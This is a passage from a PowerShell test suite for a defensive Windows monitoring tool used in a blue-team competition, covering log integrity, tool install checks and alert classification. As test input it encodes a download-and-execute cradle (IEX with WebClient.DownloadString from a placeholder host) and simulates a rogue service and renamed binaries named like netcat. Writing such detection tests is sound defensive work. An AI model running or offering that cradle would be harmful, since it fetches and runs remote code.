    if ($lines.Count -ne 80 -or $bad.Count) { "$($lines.Count) lines, $($bad.Count) corrupt" } elseif ($n -ne 80) { "counter $n (lost updates)" } elseif ($tmp.Count) { 'temp files left' } else { $true }
}
T 'interrupted write leaves the previous file intact; bounded tail reads only the end' {
    $m = New-TestModule
    $p = Join-Path $env:BULWARK_DATA 'x.json'
    & $m { param($p) Write-BwJson @{ v = 1 } $p } $p
    Set-Content "$p.1234.deadbeef.tmp" '{"v":'   # a writer that died mid-write
    $v = (& $m { param($p) Read-BwJson $p } $p).v
    $big = Join-Path $env:BULWARK_DATA 'big.jsonl'
    $sb = New-Object Text.StringBuilder; for ($i = 0; $i -lt 50000; $i++) { [void]$sb.Append("{`"i`":$i}`r`n") }; [IO.File]::WriteAllText($big, $sb.ToString())
    $tail = @(& $m { param($p) Read-BwTail $p 3 } $big)
    if ($v -ne 1) { 'previous content lost' } elseif (($tail -join '|') -ne '{"i":49997}|{"i":49998}|{"i":49999}') { "tail: $($tail -join '|')" } else { $true }
}
T 'logs damaged by a power loss (NUL bytes, half line) do not break Alerts or the journal' {
    $m = New-TestModule
    $good = '{"id":"a1","rule":"TEST","severity":"low","title":"ok","time":"2026-11-24T10:00:00Z"}'
    $bytes = [Text.Encoding]::UTF8.GetBytes($good + "`r`n" + '{"id":"a2","rule":"TE') + (New-Object byte[] 1500) + [Text.Encoding]::UTF8.GetBytes("`r`n" + $good.Replace('a1', 'a3') + "`r`n")
    [IO.File]::WriteAllBytes("$env:BULWARK_DATA\alerts.jsonl", $bytes)
    [IO.File]::WriteAllBytes("$env:BULWARK_DATA\journal.jsonl", $bytes)
    $a = @(& $m { Get-BwAlerts -Last 50 }); $j = @(& $m { Get-BwJournal -Last 50 })
    if (($a | ForEach-Object id) -join ',' -ne 'a1,a3') { "alerts: $(($a | ForEach-Object id) -join ',')" } elseif ($j.Count -ne 2) { "journal entries: $($j.Count)" } else { $true }
}
T 'failed reinstall keeps the working tool; installed status needs the files' {
    $m = New-TestModule
    $global:BwToolFile = 'tool.zip'
    Mock $m 'Get-BwToolManifest' { [pscustomobject]@{ name = 'faketool'; title = 'Fake'; version = '2'; file = $global:BwToolFile; type = 'file'; sha256 = 'AAAA'; exe = 'tool.zip'; url = 'http://invalid.invalid/x' } }
    $dir = & $m { Get-BwToolDir 'faketool' }
    New-Item -ItemType Directory "$dir\files", "$dir\download" -Force | Out-Null
    Set-Content "$dir\files\tool.exe" 'working v1'
    & $m { param($d) Write-BwJson ([ordered]@{ name = 'faketool'; version = '1'; files = @{ 'tool.exe' = 'x' } }) (Join-Path $d 'bulwark-tool.json') } $dir
    Set-Content "$dir\download\tool.zip" 'tampered download'
    $err = $null; try { & $m { Install-BwTool 'faketool' } } catch { $err = $_.Exception.Message }
    $still = (Get-Content "$dir\files\tool.exe") -eq 'working v1'
    $st1 = @(& $m { Get-BwToolStatus })[0].installed
    Remove-Item "$dir\files\tool.exe"
    $st2 = @(& $m { Get-BwToolStatus })[0]
    if (!$err) { 'bad hash accepted' } elseif (!$still) { 'working copy removed before verification' } elseif (!$st1) { 'intact tool not reported installed' } elseif ($st2.installed -or !$st2.markerOnly) { 'marker alone counted as installed' } else { $true }
}
T 'release checker: deleted, modified and added files are all caught; profile edit is only a note' {
    $tmp = Join-Path ([IO.Path]::GetTempPath()) ("bwrel-" + [guid]::NewGuid().ToString('N').Substring(0, 8))
    New-Item -ItemType Directory "$tmp\engine", "$tmp\config", "$tmp\tools" -Force | Out-Null
    Set-Content "$tmp\engine\a.ps1" 'a'; Set-Content "$tmp\engine\b.ps1" 'b'; Set-Content "$tmp\config\profile.json" '{}'
    Copy-Item (Join-Path $root 'tools\Test-BulwarkRelease.ps1') "$tmp\tools\"
    . (Join-Path $root 'tools\Test-BulwarkRelease.ps1') -Quiet -Root $tmp
    $files = [ordered]@{}; foreach ($f in Get-ChildItem $tmp -Recurse -File) { $files[$f.FullName.Substring($tmp.Length + 1).Replace('\', '/')] = Get-BwReleaseHash $f.FullName }
    [IO.File]::WriteAllText("$tmp\release.json", ([ordered]@{ version = 't'; source = 'test'; editable = @('config/profile.json'); files = $files } | ConvertTo-Json))
    $ok = Test-BwReleaseFolder $tmp
    Remove-Item "$tmp\engine\b.ps1"; Set-Content "$tmp\engine\a.ps1" 'evil'; Set-Content "$tmp\engine\c.ps1" 'new'; Set-Content "$tmp\config\profile.json" '{"team":5}'
    $bad = Test-BwReleaseFolder $tmp
    $p = $bad.problems -join ' | '
    & powershell.exe -NoProfile -ExecutionPolicy Bypass -File "$tmp\tools\Test-BulwarkRelease.ps1" -Root $tmp -Quiet; $code = $LASTEXITCODE
    if (!$ok.ok) { "clean copy failed: $($ok.problems -join ';')" } elseif ($p -notmatch 'MISSING: engine/b.ps1' -or $p -notmatch 'MODIFIED: engine/a.ps1' -or $p -notmatch 'UNEXPECTED: engine/c.ps1') { "problems: $p" }
    elseif ($p -match 'profile') { 'profile edit treated as tampering' } elseif ($code -ne 1) { "exit code $code" } else { $true }
}

# ======================================================================== operator feedback (alert noise, empty fixes, who is who)
T 'expected activity: scorer WinRM command is quiet; download cradle and unknown service still alert' {
    $m = New-TestModule
    $enc = { param($t) [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($t)) }
    $r = & $m { param($e1, $e2) $script:BwAlertScorers = @('easypcr')
        @((Get-BwExpectedActivity 'EXEC-ENCODED-PS' @{ commandLine = "powershell.exe -EncodedCommand $e1"; parent = 'C:\Windows\System32\winrshost.exe'; user = 'AD\someone' }),
          (Get-BwExpectedActivity 'EXEC-ENCODED-PS' @{ commandLine = "powershell.exe -enc $e2"; parent = 'C:\Windows\System32\winrshost.exe'; user = 'AD\easypcr' }),
          (Get-BwExpectedActivity 'SERVICE-NEW' @{ service = 'evilsvc'; path = 'C:\Users\Public\x.exe' }),
          (Get-BwExpectedActivity 'SERVICE-NEW' @{ service = 'CDPUserSvc_4a1b2'; path = 'C:\Windows\system32\svchost.exe -k UnistackSvcGroup' }),
          (Get-BwExpectedActivity 'FIREWALL-RULE-ADDED' @{ rule = '@{Microsoft.Windows.StartMenuExperienceHost_10.0}' })) } (& $enc '$ProgressPreference = ''SilentlyContinue'';hostname') (& $enc 'IEX (New-Object Net.WebClient).DownloadString(''http://x/a'')')
    if (!$r[0]) { 'scorer hostname command alerted' } elseif ($r[1]) { "download cradle hidden: $($r[1])" } elseif ($r[2]) { "unknown service hidden: $($r[2])" } elseif (!$r[3]) { 'per-user service alerted' } elseif (!$r[4]) { 'package firewall rule alerted' } else { $true }
}
T 'fix with no data on a non-failing check is a noop (never runs over nothing)' {
    $m = New-TestModule -Dc; Set-FakeProbes $m $true
    & $m { $script:Checks.Add(@{ Id = 'TEST-EMPTY'; Title = 't'; Category = 'Test'; Severity = 'low'; Phase = 2; Scoring = 'none'; ScoringNote = ''; Attack = @(); Description = ''; Manual = ''; Irreversible = $false; Review = $false; Reboot = $false; FixLabel = 'x'
            Test = { New-BwResult -Status warn -Summary 'nothing found' }; Fix = { param($Ctx, $Result) foreach ($p in @($Result.data)) { $global:BwTestRan = "ran on [$p]" } } }) | Out-Null }
    $global:BwTestRan = $null
    $e = & $m { Invoke-BwFix 'TEST-EMPTY' }
    $nd = & $m { (New-BwResult -Status pass -Summary 'x').data }
    if ($global:BwTestRan) { $global:BwTestRan } elseif ($e.outcome -ne 'noop') { "outcome $($e.outcome)" } elseif (@($nd).Count -ne 0) { 'null data became one item' } else { $true }
}
T 'live view: team, scorer and computer are known; an outside address and a stranger account are not' {
    $m = New-TestModule
    $r = & $m {
        $who = [ordered]@{ nets = @('172.20.240.0/24'); scorerIps = @('172.31.21.1'); infra = @('172.20.240.254'); scorers = @('easypcr'); candidates = @('jdoe'); team = @('howard.john', 'administrator') }
        @((Get-BwIpClass $who '172.20.240.50'), (Get-BwIpClass $who '172.31.21.1'), (Get-BwIpClass $who '172.20.240.254'), (Get-BwIpClass $who '10.66.6.6'),
          (Get-BwUserClass $who 'AD\EASYPCR'), (Get-BwUserClass $who 'jdoe@ad.ccdc.test'), (Get-BwUserClass $who 'AD\CCDC-AD$'), (Get-BwUserClass $who 'AD\howard.john'), (Get-BwUserClass $who 'AD\redteam'))
    }
    $want = 'team', 'scorer', 'team-infra', 'unknown', 'scorer', 'scorer-candidate', 'computer', 'team', 'unknown'
    $bad = @(for ($i = 0; $i -lt $want.Count; $i++) { if ($r[$i] -ne $want[$i]) { "#${i}: $($r[$i]) (want $($want[$i]))" } })
    if ($bad.Count) { $bad -join '; ' } else { $true }
}

T 'staged tools: renamed copies of Windows programs (powershell as svch0st, whoami as nc64) are caught; same-name copies are not' {
    $m = New-TestModule
    $d = Join-Path $env:BULWARK_DATA 'staging'; New-Item -ItemType Directory $d -Force | Out-Null
    Copy-Item "$env:WINDIR\System32\WindowsPowerShell\v1.0\powershell.exe" "$d\svch0st.exe"; Copy-Item "$env:WINDIR\System32\whoami.exe" "$d\nc64.exe"; Copy-Item "$env:WINDIR\System32\whoami.exe" "$d\whoami.exe"
    $x = @(& $m { param($d) $script:BwStagingDirs = @($d); Get-BwStagedFiles @{} } $d)
    $ren = @($x | Where-Object trust -eq 'renamed' | ForEach-Object { Split-Path $_.path -Leaf } | Sort-Object)
    if (($ren -join ',') -ne 'nc64.exe,svch0st.exe') { "renamed found: $($ren -join ',') (all: $(@($x | ForEach-Object { "$(Split-Path $_.path -Leaf)=$($_.trust)" }) -join ', '))" } else { $true }
}

T 'made-by-Bulwark: a Red Team account made before Bulwark closes its session stays an alert; our own team admin does not' {
    $m = New-TestModule
    $r = & $m {
        $now = Get-Date
        Add-BwJournal ([ordered]@{ journalId = 'j1'; type = 'response'; checkId = 'LIVE'; title = 'Closed WinRM shell of CCDC\rt.evil'; time = $now.ToString('o'); outcome = 'done' })
        Add-BwJournal ([ordered]@{ journalId = 'j2'; type = 'response'; checkId = 'ID-ADMIN'; title = 'Created team admin blue.jordan'; time = $now.ToString('o'); outcome = 'done' })
        $script:BwOurWindows = @(Get-BwActivityWindows)
        $l = New-Object System.Collections.ArrayList
        Add-BwAlert $l 'ACCOUNT-CREATED' 'high' 'User account created: rt.evil' 'T1136' @{ account = 'rt.evil' } $now.AddSeconds(-120).ToString('o')
        Add-BwAlert $l 'PRIV-GROUP-ADD' 'high' 'Added to Domain Admins: rt.evil' 'T1098' @{ member = 'CN=rt.evil,CN=Users,DC=x' } $now.AddSeconds(-110).ToString('o')
        Add-BwAlert $l 'ACCOUNT-CREATED' 'high' 'User account created: blue.jordan' 'T1136' @{ account = 'blue.jordan' } $now.AddSeconds(-2).ToString('o')
        @($l | ForEach-Object { "$($_.severity)|$($_.response)" })
    }
    if ($r[0] -match 'Made by Bulwark' -or $r[1] -match 'Made by Bulwark') { "Red Team activity hidden: $($r[0]) / $($r[1])" } elseif ($r[2] -notmatch 'Made by Bulwark') { "own team admin not recognised: $($r[2])" } else { $true }
}

T 'member monitoring: an alert from a member names that machine and is never labelled Made by Bulwark' {
    $m = New-TestModule
    $r = @(& $m {
        $now = Get-Date
        Add-BwJournal ([ordered]@{ journalId = 'j1'; type = 'response'; checkId = 'ID-ADMIN'; title = 'Created team admin blue.jordan'; time = $now.ToString('o'); outcome = 'done' })
        $script:BwOurWindows = @(Get-BwActivityWindows)
        $l = New-Object System.Collections.ArrayList
        $script:BwEvHost = 'CCDC-SQL'
        Add-BwAlert $l 'ACCOUNT-CREATED' 'high' 'User account created: blue.jordan' 'T1136' @{ account = 'blue.jordan' } $now.ToString('o')
        $script:BwEvHost = $null
        Add-BwAlert $l 'ACCOUNT-CREATED' 'high' 'User account created: blue.jordan' 'T1136' @{ account = 'blue.jordan' } $now.ToString('o')
        @($l | ForEach-Object { "$($_.host)|$($_.title)|$($_.severity)" })
    })
    if ($r[0] -ne 'CCDC-SQL|[CCDC-SQL] User account created: blue.jordan|high') { "member alert: $($r[0])" }
    elseif ($r[1] -ne "$env:COMPUTERNAME|User account created: blue.jordan|info") { "DC alert: $($r[1])" } else { $true }
}

T 'member monitoring: wecutil runtime status is parsed per member (host, status, error, heartbeat)' {
    $m = New-TestModule
    Mock $m 'Get-Service' { [pscustomobject]@{ Status = 'Running' } }
    Mock $m 'wecutil.exe' { $global:LASTEXITCODE = 0; @('Subscription: Bulwark-Members', "`tRunTimeStatus: Active", "`tLastError: 0", "`tEventSources:", "`t`tCCDC-SQL.ad.ccdc.test", "`t`t`tRunTimeStatus: Active", "`t`t`tLastError: 0", "`t`t`tLastHeartbeatTime: 2026-12-03T10:37:05.042", "`t`tCCDC-WIN11.ad.ccdc.test", "`t`t`tRunTimeStatus: Inactive", "`t`t`tLastError: 5") }
    $x = @(& $m { Get-BwWefSources })
    if ($x.Count -ne 2) { "$($x.Count) sources" }
    elseif ($x[0].host -ne 'CCDC-SQL.ad.ccdc.test' -or $x[0].status -ne 'Active' -or !$x[0].lastHeartbeat -or $x[0].lastHeartbeat.Minute -ne 37) { "SQL: $($x[0] | ConvertTo-Json -Compress)" }
    elseif ($x[1].status -ne 'Inactive' -or $x[1].lastError -ne '5' -or $x[1].lastHeartbeat) { "WIN11: $($x[1] | ConvertTo-Json -Compress)" } else { $true }
}

T 'member monitoring: the subscription is well-formed, Domain Computers only, and its query matches itself' {
    $m = New-TestModule
    & $m {
        $x = [xml](Get-BwWefSubscriptionXml); $q = [xml]$x.Subscription.Query.'#cdata-section'
        $paths = @($q.QueryList.Query | ForEach-Object { $_.Select } | ForEach-Object Path | Select-Object -Unique)
        if ("$($x.Subscription.AllowedSourceDomainComputers)" -ne 'O:NSG:NSD:(A;;GA;;;DC)(A;;GA;;;NS)') { "allowed sources: $($x.Subscription.AllowedSourceDomainComputers)" }
        elseif ($paths -notcontains 'Security' -or $paths -notcontains 'Microsoft-Windows-Sysmon/Operational') { "channels: $($paths -join ', ')" }
        elseif (@($q.QueryList.Query | Where-Object { @($_.Select | Where-Object Path -eq 'Microsoft-Windows-Sysmon/Operational').Count -and @($_.Select).Count -gt 1 }).Count) { 'Sysmon shares a query with other channels (a member without Sysmon would lose them)' }
        elseif (!(Test-BwWefSubscriptionMatches (Get-BwWefSubscriptionXml))) { 'does not match itself' } else { $true }
    }
}

Remove-Item $regKey -Recurse -Force -ErrorAction SilentlyContinue
Remove-Module Bulwark -ErrorAction SilentlyContinue
Write-Host "SUMMARY pass=$script:pass fail=$script:fail"
exit $script:fail
